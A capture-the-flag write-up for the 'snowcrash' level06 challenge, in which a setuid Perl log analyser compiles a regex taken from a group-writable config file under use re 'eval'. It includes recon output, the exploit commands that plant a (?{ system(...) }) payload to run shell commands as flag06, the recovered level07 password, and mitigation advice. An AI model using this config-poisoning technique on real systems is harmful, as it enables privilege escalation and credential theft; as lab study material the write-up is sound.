# level06 — SUID Perl wrapper, group-writable config, `use re 'eval'`

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/level06/raven` — setuid `flag06`, setgid `raven`, mode `4750` |
| **Behind it** | `/opt/snowcrash/level06/raven.pl` — readable by group `raven` |
| **Entry point** | `/etc/raven/raven.conf` is `-rw-rw-r-- root raven`, and `level06` is a member of `raven` |
| **Class** | Untrusted configuration → Perl regex code execution (`use re 'eval'` + `(?{ })`) |
| **Executed as** | `flag06` — `uid=2006(flag06)` |
| **Credential recovered** | `wizelohxamaiuiia2uinaes4a` (password for `level07`) |

The level06 README hint is:

```
Nothing passes through the Raven unread.
```

## 2. Recon

```
$ cat ~/README
Nothing passes through the Raven unread.

$ id
uid=1007(level06) gid=1009(level06) groups=1009(level06),1001(levelgroup),4006(raven)

$ getent group raven
raven:x:4006:level06
```

The home directory holds nothing but dotfiles and the README. The target is
under `/opt/snowcrash/level06/`:

```
-r-sr-x--- 1 flag06 raven 16224 Jun  9 19:03 raven
-r--r----- 1 flag06 raven 10486 Jun  9 19:03 raven.pl
```

`raven` is **setuid `flag06`, setgid `raven`** and executable by group
`raven`; `level06` is in that group, so the binary is runnable. `raven.pl` is
readable by the same group, which is how the source below was obtained.

There is no daemon, timer or cron entry for raven on this VM — the binary is
invoked by hand, so there is no race to win.

## 3. What the binary is

```
$ file raven
setuid ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped

$ strings -n5 raven | head -40
setresgid
setresuid
getegid
geteuid
execl
raven: setresuid
/usr/bin/perl
raven: execl
/opt/snowcrash/level06/raven.pl
raven_wrapper.c
```

A small C wrapper (`raven_wrapper.c`): it calls `setresgid()`/`setresuid()` to
become `flag06` and then `execl("/usr/bin/perl", ..., "/opt/snowcrash/level06/raven.pl")`.
Everything interesting therefore happens in the Perl script, running with the
effective uid of `flag06`.

## 4. The bug

`raven.pl` is a log analyser. Three pieces combine badly:

```perl
use re 'eval';                                   # (1)

my %CONFIG = (
    ...
    loglevel_pattern => '^(DEBUG|INFO|WARN|ERROR):',   # (2)
);
my $CONFIG_FILE = '/etc/raven/raven.conf';

sub load_config {
    ...
        if ($line =~ /^\s*([\w_]+)\s*=\s*(.*?)\s*$/) {
            my ($key, $val) = ($1, $2);
            ...
            $CONFIG{$key} = $val if exists $CONFIG{$key};   # (3)
        }
}

sub process_log_file {
    ...
    while (my $line = <$fh>) {
        ...
        if ($line =~ /$pattern/) {                # (4)
```

1. `use re 'eval'` is what allows `(?{ CODE })` and `(??{ CODE })` assertions
   in a pattern that is compiled **at runtime**. Without it, such a pattern
   dies with `Eval-group not allowed at runtime`.
2. `loglevel_pattern` is one of the recognised config keys, so it can be set
   from the file.
3. Config values are copied straight into `%CONFIG`. The only content check is
   the INI parser — no validation of what a pattern may contain.
4. The stored value is interpolated into the match operator. At match time the
   code block runs **inside the perl process**, i.e. as `flag06`.

The delivery file is `/etc/raven/raven.conf`:

```
$ ls -la /etc/raven/raven.conf
-rw-rw-r-- 1 root raven 154 Jun  9 19:03 /etc/raven/raven.conf
```

`level06` is in group `raven`, so the file is writable. No directory write is
needed — the file already exists and is group-writable, so it is overwritten in
place.

Two runtime details had to be satisfied to reach the match:

- `main()` calls `validate_log_dir($CONFIG{log_dir})`, which `die`s unless the
  directory exists and is readable — so `log_dir` is repointed at a directory
  we own.
- `collect_log_files()` needs at least one regular file that is neither too
  large (`max_size`) nor too old (`retention_days`). A one-line log file we
  create ourselves is enough.

Paths considered and rejected: `maybe_archive()` runs
`system('/bin/gzip', '-c', $src)` — list form, no shell, not injectable;
`write_report()` only yields a file-write primitive as `flag06`.

## 5. Exploit

```bash
# keep the original for the record and for restoring afterwards
cat /etc/raven/raven.conf > /tmp/raven.conf.orig

# a log directory and file we control
mkdir -p /tmp/rlogs && echo "INFO: hello" > /tmp/rlogs/a.log

# poisoned configuration
printf '%s\n' \
  'log_dir = /tmp/rlogs' \
  'max_size = 10485760' \
  'retention_days = 7' \
  'loglevel_pattern = (?{ system("/bin/sh","-c","/usr/bin/id > /tmp/f6; /bin/ls -la /home/flag06 >> /tmp/f6; /bin/cat /home/flag06/.flag >> /tmp/f6"); 1 })(DEBUG|INFO|WARN|ERROR):' \
  > /tmp/raven.conf.new
cat /tmp/raven.conf.new > /etc/raven/raven.conf

# trigger
/opt/snowcrash/level06/raven
cat /tmp/f6
```

Why this payload:

- `log_dir = /tmp/rlogs` satisfies `validate_log_dir` and gives the scanner a
  readable, fresh, small file.
- The assertion is placed before the real pattern and followed by `; 1`, so the
  code block always executes and always succeeds regardless of the line.
- No `#` in the value: `load_config` runs `$val =~ s/#.*$//` and would truncate
  the payload.
- `system()` is called in **list form** with an explicit `/bin/sh -c`. The
  wrapper's perl runs setuid, which makes perl enable taint mode; list-form
  `system` with absolute paths avoids `Insecure $ENV{PATH}` errors.

## 6. Proof of execution

```
$ /opt/snowcrash/level06/raven; echo "raven_exit=$?"
Raven log analyser v2.4.1
  Total lines   : 1
  Matched       : 1
  Skipped files : 0
  Errors        : 0
raven_exit=0

$ ls -la /tmp/f6; cat /tmp/f6
-rw-rw-r-- 1 flag06 level06 437 Nov 20 15:52 /tmp/f6
uid=2006(flag06) gid=1009(level06) groups=1009(level06),1001(levelgroup),4006(raven)
total 24
drwxr-x--- 2 flag06 flag06 4096 Jun  9 19:03 .
drwxr-xr-x 37 root   root  4096 Jun  9 19:04 ..
-rw-r--r-- 1 flag06 flag06  220 Mar 31  2024 .bash_logout
-rw-r--r-- 1 flag06 flag06 3771 Mar 31  2024 .bashrc
-r-------- 1 flag06 flag06   26 Jun  9 19:03 .flag
-rw-r--r-- 1 flag06 flag06  807 Mar 31  2024 .profile
wizelohxamaiuiia2uinaes4a
```

The payload ran with `euid=2006(flag06)`; `.flag` is 26 bytes, i.e. the 25
characters plus a newline.

Restore the VM configuration after the level is solved:

```bash
cat /tmp/raven.conf.orig > /etc/raven/raven.conf
```

## 7. Root cause and mitigation

- **Root cause:** a privileged program takes a regular expression — i.e. *code*
  — from a file writable by a group whose members are unprivileged, and
  compiles it at runtime with code assertions enabled (`use re 'eval'`). The
  setuid wrapper then executes that code as `flag06`.
- **Mitigation:** never let a configuration file that feeds a privileged process
  be group-writable by users (root-owned, `0644`); drop `use re 'eval'`
  entirely and build patterns from a fixed allow-list; treat every config value
  as data, not code.
